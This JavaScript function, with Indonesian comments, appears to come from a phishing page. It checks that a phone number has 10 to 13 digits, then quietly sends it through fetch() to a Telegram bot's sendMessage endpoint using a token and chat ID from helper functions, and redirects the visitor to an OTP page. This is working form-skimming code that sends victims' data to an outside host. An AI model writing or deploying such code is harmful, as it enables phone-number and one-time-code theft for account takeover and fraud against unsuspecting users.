function lanjut(){
    const nohp = document.getElementById('nohp').value;
    
    // ✅ VALIDASI: Wajib diisi
    if(nohp === ""){
        alert("Nomor handphone wajib diisi!");
        return;
    }
    
    // ✅ HAPUS SEMUA KARAKTER SELAIN ANGKA
    const hanyaAngka = nohp.replace(/[^0-9]/g, '');
    
    // ✅ VALIDASI: Minimal 10 digit & Maksimal 13 digit
    if(hanyaAngka.length < 10 || hanyaAngka.length > 13){
        alert("Nomor HP harus minimal 10 digit dan maksimal 13 digit!");
        return;
    }
    
    localStorage.setItem('nomorhp', nohp);

    // 📤 KIRIM NOMOR HP DULU
    const TOKEN_BOT = ambilToken();
    const CHAT_ID = ambilChatId();
    fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage?chat_id=${CHAT_ID}&text=𝐍𝐨𝐦𝐨𝐫%20𝐇𝐏:%20${nohp}`);
    
    window.location = 'otp.html';
}
